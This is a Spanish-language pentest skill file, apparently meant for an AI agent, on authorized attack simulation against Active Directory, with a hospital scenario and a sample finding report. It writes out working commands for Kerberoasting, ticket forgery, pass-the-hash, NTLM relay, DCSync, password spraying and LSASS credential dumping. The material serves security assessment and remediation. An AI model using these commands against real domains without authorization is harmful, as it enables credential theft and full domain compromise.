---
name: ejecucion-de-simulacion-de-ataques-en-active-directory
description: 'Ejecuta simulaciones autorizadas de ataques contra entornos de Active Directory
  para identificar configuraciones erróneas, credenciales débiles, rutas de privilegios peligrosas y
  relaciones de confianza explotables que podrían conducir al compromiso del dominio. El evaluador
  usa BloodHound para análisis de rutas de ataque, Mimikatz para extracción de credenciales e
  Impacket para ataques a nivel de protocolo incluyendo Kerberoasting, AS-REP Roasting y
  abuso de delegación. Se activa para solicitudes que involucren pentest de Active Directory, simulación de
  ataques AD, pruebas de compromiso de dominio o evaluación de ataques Kerberos.

  '
domain: ciberseguridad
subdomain: pruebas-de-penetracion
tags:
- Active-Directory
- BloodHound
- Mimikatz
- Kerberoasting
- compromiso-de-dominio
d3fend_techniques:
- Application Protocol Command Analysis
- Network Isolation
- Network Traffic Analysis
- Client-server Payload Profiling
- Network Traffic Community Deviation
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1003
---
# Ejecución de Simulación de Ataques en Active Directory

## Cuándo Usar

- Al evaluar la seguridad de un dominio y bosque de Active Directory frente a técnicas de ataque comunes y avanzadas
- Al identificar rutas de ataque desde un usuario de dominio de bajos privilegios hasta Domain Admin usando análisis de relaciones de privilegios
- Al validar que las configuraciones de seguridad de Kerberos, políticas de credenciales y ajustes de delegación resistan ataques conocidos
- Al probar las capacidades de detección del SOC y herramientas EDR frente a TTP específicas de Active Directory
- Al evaluar la efectividad de modelos de administración escalonada y estaciones de trabajo de acceso privilegiado

**No usar** sin autorización explícita por escrito del propietario del dominio, contra controladores de dominio de producción en horario laboral salvo aprobación, ni para pruebas que puedan causar bloqueos de cuentas afectando a usuarios reales sin coordinación previa.

## Requisitos Previos

- Autorización por escrito especificando el dominio AD objetivo, restricciones de pruebas y cualquier cuenta o sistema fuera de alcance
- Cuenta de usuario de dominio de bajos privilegios (punto de partida mínimo) para simular una posición realista de atacante
- Estación de trabajo de pruebas unida al dominio o acceso de red a los controladores de dominio en los puertos 88, 135, 139, 389, 445, 636, 3268 y 3269
- BloodHound Community Edition o Enterprise con recopiladores SharpHound/AzureHound
- Toolkit Impacket, Mimikatz (o pypykatz), Rubeus y CrackMapExec instalados en la plataforma de ataque
- Hashcat o John the Ripper con diccionarios actuales (`rockyou.txt`, SecLists) para descifrado de credenciales sin conexión

## Flujo de Trabajo

### Paso 1: Reconocimiento de Active Directory

Enumera el entorno AD desde una posición de usuario de dominio de bajos privilegios:

- **Enumeración de dominio**: `Get-ADDomain` o `crackmapexec smb <dc_ip> -u <user> -p <pass> --domains` para identificar nombre de dominio, nivel funcional, controladores de dominio y confianzas del bosque
- **Enumeración de usuarios**: `Get-ADUser -Filter * -Properties ServicePrincipalName,AdminCount,PasswordLastSet` para identificar cuentas de servicio, cuentas privilegiadas y contraseñas antiguas
- **Enumeración de grupos**: Mapear la membresía de grupos de alto valor (Domain Admins, Enterprise Admins, Schema Admins, Account Operators, Backup Operators) usando `net group "Domain Admins" /domain`
- **Enumeración de GPO**: `Get-GPO -All | Get-GPOReport -ReportType XML` para identificar configuraciones de políticas de grupo incluyendo políticas de contraseñas, ajustes de auditoría y despliegue de software
- **Enumeración de confianzas**: `nltest /domain_trusts /all_trusts` para mapear confianzas entre dominios y entre bosques, anotando dirección y transitividad
- **Consultas LDAP**: Usar `ldapsearch` o ADExplorer para buscar cuentas con banderas `userAccountControl` que indiquen "password never expires", "password not required" o "DES-only Kerberos"

### Paso 2: Análisis de Rutas de Ataque con BloodHound

Recopila y analiza datos de relaciones de AD para identificar las rutas más cortas hacia Domain Admin:

- Ejecutar recopilador SharpHound: `SharpHound.exe -c All,GPOLocalGroup --outputdirectory C:\temp\` para recopilar usuarios, grupos, sesiones, ACL, confianzas y datos de GPO
- Importar la salida JSON en BloodHound y ejecutar consultas integradas:
  - "Shortest Paths to Domain Admins from Owned Principals"
  - "Find Principals with DCSync Rights"
  - "Find Computers where Domain Users are Local Admin"
  - "Shortest Paths to Unconstrained Delegation Systems"
  - "Find All Paths from Kerberoastable Users"
- Marcar el usuario comprometido como "owned" en BloodHound y analizar las rutas de ataque resultantes
- Identificar rutas de ataque basadas en ACL: `GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword` en objetos de alto valor
- Documentar cada ruta de ataque identificada con la cadena de relaciones y objetos afectados

### Paso 3: Ataques Kerberos

Ejecuta ataques basados en Kerberos contra las cuentas vulnerables identificadas:

- **Kerberoasting**: Solicitar tickets TGS para cuentas con SPN: `impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc_ip> -request -outputfile kerberoast.hashes`. Descifrar sin conexión con `hashcat -m 13100 kerberoast.hashes /usr/share/wordlists/rockyou.txt`
- **AS-REP Roasting**: Apuntar a cuentas sin preautenticación Kerberos: `impacket-GetNPUsers <domain>/ -dc-ip <dc_ip> -usersfile users.txt -format hashcat -outputfile asrep.hashes`. Descifrar con `hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt`
- **Silver Ticket**: Si se descifra el hash NTLM de una cuenta de servicio, falsificar un ticket TGS para ese servicio usando `impacket-ticketer -nthash <hash> -domain-sid <sid> -domain <domain> -spn <service/host> <username>`
- **Golden Ticket**: Si se obtiene el hash `krbtgt` (compromiso post-dominio), falsificar un TGT: `mimikatz "kerberos::golden /user:Administrator /domain:<domain> /sid:<sid> /krbtgt:<hash> /ticket:golden.kirbi"`
- **Abuso de Delegación Sin Restricciones**: Identificar equipos con delegación sin restricciones. Coaccionar autenticación desde un Controlador de Dominio usando PrinterBug o PetitPotam, y luego capturar el TGT del DC desde memoria.

### Paso 4: Ataques a Credenciales y Movimiento Lateral

Explota las credenciales recolectadas para moverte por el dominio:

- **Pass-the-Hash**: `impacket-psexec <domain>/<user>@<target> -hashes <LM:NTLM>` para ejecutar comandos en sistemas donde la cuenta comprometida tiene admin local
- **Pass-the-Ticket**: `export KRB5CCNAME=ticket.ccache && impacket-psexec <domain>/<user>@<target> -k -no-pass` para usar tickets Kerberos capturados o falsificados
- **Retransmisión NTLM**: Configurar `impacket-ntlmrelayx -t ldap://<dc_ip> --escalate-user <user>` y coaccionar autenticación para retransmitir credenciales NTLM y escalar privilegios
- **DCSync**: Si se obtienen derechos DCSync (Replicating Directory Changes): `impacket-secretsdump <domain>/<user>:<pass>@<dc_ip> -just-dc-ntlm` para volcar todos los hashes de contraseñas del dominio
- **Password spraying**: `crackmapexec smb <dc_ip> -u users.txt -p 'Winter2025!' --no-bruteforce` probando una contraseña en todas las cuentas para evitar bloqueos
- **Volcado de LSASS**: En hosts comprometidos, extraer credenciales de la memoria de LSASS usando `mimikatz "sekurlsa::logonpasswords"` o `procdump -ma lsass.exe lsass.dmp` seguido de extracción sin conexión

### Paso 5: Escalada de Privilegios a Domain Admin

Encadena las rutas de ataque descubiertas para escalar desde un usuario de bajos privilegios hasta Domain Admin:

- Seguir la ruta más corta identificada en BloodHound ejecutando cada relación (p. ej., `GenericWrite` en usuario -> establecer SPN -> Kerberoast -> descifrar contraseña -> usuario miembro de grupo con `WriteDACL` en Domain Admins -> otorgarse membresía)
- Explotar contraseñas de Group Policy Preferences (GPP) si se encuentran: `crackmapexec smb <dc_ip> -u <user> -p <pass> -M gpp_autologon`
- Apuntar a LAPS (Local Administrator Password Solution) si está desplegado: consultar contraseñas LAPS con `Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd`
- Abusar de servicios de certificados (AD CS) con Certipy: `certipy find -vulnerable -u <user>@<domain> -p <pass> -dc-ip <dc_ip>` para encontrar plantillas de certificados explotables (ESC1-ESC8)
- Documentar la cadena de ataque completa desde el usuario inicial hasta Domain Admin con cada credencial, herramienta y técnica utilizada

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Kerberoasting** | Solicitar tickets TGS de Kerberos para cuentas con Service Principal Names y descifrarlos sin conexión para recuperar la contraseña en texto plano de la cuenta de servicio |
| **AS-REP Roasting** | Solicitar respuestas AS-REP de Kerberos para cuentas sin preautenticación habilitada y descifrar la marca de tiempo cifrada sin conexión |
| **DCSync** | Usar privilegios de replicación del servicio de directorio (`DS-Replication-Get-Changes-All`) para replicar datos de contraseñas desde un controlador de dominio, imitando el comportamiento de un DC |
| **BloodHound** | Herramienta de análisis de Active Directory basada en grafos que mapea relaciones de privilegios e identifica rutas de ataque desde cualquier usuario hacia objetivos de alto valor como Domain Admin |
| **Delegación Sin Restricciones** | Configuración de delegación Kerberos donde un servicio puede suplantar a cualquier usuario ante cualquier otro servicio, permitiendo la captura de TGT de los usuarios que se conectan |
| **Pass-the-Hash** | Técnica de autenticación que usa un hash NTLM directamente en lugar de la contraseña en texto plano, explotando la autenticación NTLM de Windows |
| **Abuso de AD CS** | Explotar plantillas mal configuradas de Active Directory Certificate Services para solicitar certificados que otorgan privilegios elevados o suplantan a otros usuarios |
| **Retransmisión NTLM** | Reenviar autenticación NTLM capturada a un servicio diferente para autenticarse como la víctima, efectivo cuando no se exige la firma SMB |

## Herramientas y Sistemas

- **BloodHound**: Herramienta de análisis de rutas de ataque que ingiere datos de AD recopilados por SharpHound para visualizar e identificar rutas de escalada de privilegios a través de relaciones de objetos
- **Impacket**: Toolkit de Python para interacciones de protocolos de red incluyendo ataques Kerberos (`GetUserSPNs`, `GetNPUsers`), volcado de credenciales (`secretsdump`) y ejecución remota (`psexec`, `wmiexec`)
- **Mimikatz**: Herramienta de post-explotación para extraer credenciales en texto plano, hashes NTLM y tickets Kerberos de la memoria de Windows (proceso LSASS)
- **CrackMapExec**: Herramienta de ataque multiprotocolo para entornos Active Directory que soporta SMB, LDAP, WinRM y MSSQL con módulos integrados para password spraying y enumeración
- **Certipy**: Herramienta en Python para enumerar y explotar configuraciones erróneas de Active Directory Certificate Services (AD CS)

## Escenarios Comunes

### Escenario: Evaluación de Compromiso de Dominio para una Organización de Salud

**Contexto**: Una red hospitalaria con un único bosque de Active Directory que contiene 5.000 cuentas de usuario, 800 objetos de equipo y 15 controladores de dominio en 3 sitios. El evaluador comienza con una sola cuenta de usuario de dominio de bajos privilegios. El objetivo es determinar si un atacante con credenciales de empleado robadas podría escalar a Domain Admin.

**Enfoque**:
1. Ejecutar SharpHound para recopilar datos de relaciones de AD e importarlos en BloodHound
2. BloodHound revela una ruta: usuario propio -> miembro del grupo IT-Support -> `GenericAll` en cuenta `SVC-SQL` -> `SVC-SQL` tiene SPN -> Kerberoast -> `SVC-SQL` es admin local en `DB-SERVER-01` -> `DB-SERVER-01` tiene una sesión activa de Domain Admin
3. Realizar Kerberoasting a `SVC-SQL`, descifrar la contraseña débil (`Summer2023!`) en 12 minutos usando hashcat
4. Usar credenciales de `SVC-SQL` para acceder a `DB-SERVER-01` mediante psexec
5. Extraer credenciales de Domain Admin de la memoria de LSASS en `DB-SERVER-01`
6. Validar el compromiso del dominio realizando DCSync para volcar todos los hashes del dominio
7. Informar la cadena completa de ataque con remediación: establecer contraseñas de 25+ caracteres en cuentas de servicio, habilitar cifrado Kerberos solo AES, eliminar derechos innecesarios de admin local e implementar administración escalonada

**Errores Comunes**:
- Ejecutar SharpHound con métodos de recopilación ruidosos en horas pico, alertando al SOC por exceso de consultas LDAP
- Realizar password spraying sin verificar primero la política de bloqueo del dominio, bloqueando cientos de cuentas
- Olvidar probar vulnerabilidades de AD CS que a menudo proporcionan la ruta más rápida hacia Domain Admin
- No verificar cuentas de equipo antiguas que aún puedan tener credenciales en caché o sesiones activas

## Formato de Salida

```
## Finding: Service Account Vulnerable to Kerberoasting with Weak Password

**ID**: AD-002
**Severity**: Critical (CVSS 9.1)
**Affected Object**: SVC-SQL@corp.example.com (Service Account)
**Attack Technique**: MITRE ATT&CK T1558.003 - Kerberoasting

**Description**:
The service account SVC-SQL has a Service Principal Name (MSSQLSvc/db-server-01.corp.example.com:1433)
registered in Active Directory and uses a weak password that was cracked in 12 minutes
using hashcat with the rockyou.txt wordlist. This account has local administrator
privileges on DB-SERVER-01, which had an active Domain Admin session at the time of
testing.

**Attack Chain**:
1. Requested TGS ticket: impacket-GetUserSPNs corp.example.com/testuser:password -request
2. Cracked hash: hashcat -m 13100 hash.txt rockyou.txt (cracked in 12m: Summer2023!)
3. Lateral movement: impacket-psexec corp.example.com/SVC-SQL:Summer2023!@db-server-01
4. Credential extraction: mimikatz sekurlsa::logonpasswords -> Domain Admin NTLM hash

**Impact**:
Complete domain compromise from a single low-privilege domain user account. An attacker
could access all 5,000 user accounts, 800 computer objects, and all data within the domain.

**Remediation**:
1. Set a 25+ character randomly generated password for SVC-SQL and all service accounts
2. Migrate to Group Managed Service Accounts (gMSA) which rotate 120-character passwords automatically
3. Enable AES256 encryption for Kerberos and disable RC4 (DES) encryption
4. Remove SVC-SQL from local administrator groups on DB-SERVER-01
5. Implement Protected Users group for privileged accounts to prevent credential caching
6. Deploy Microsoft Defender for Identity to detect Kerberoasting and DCSync attacks
```
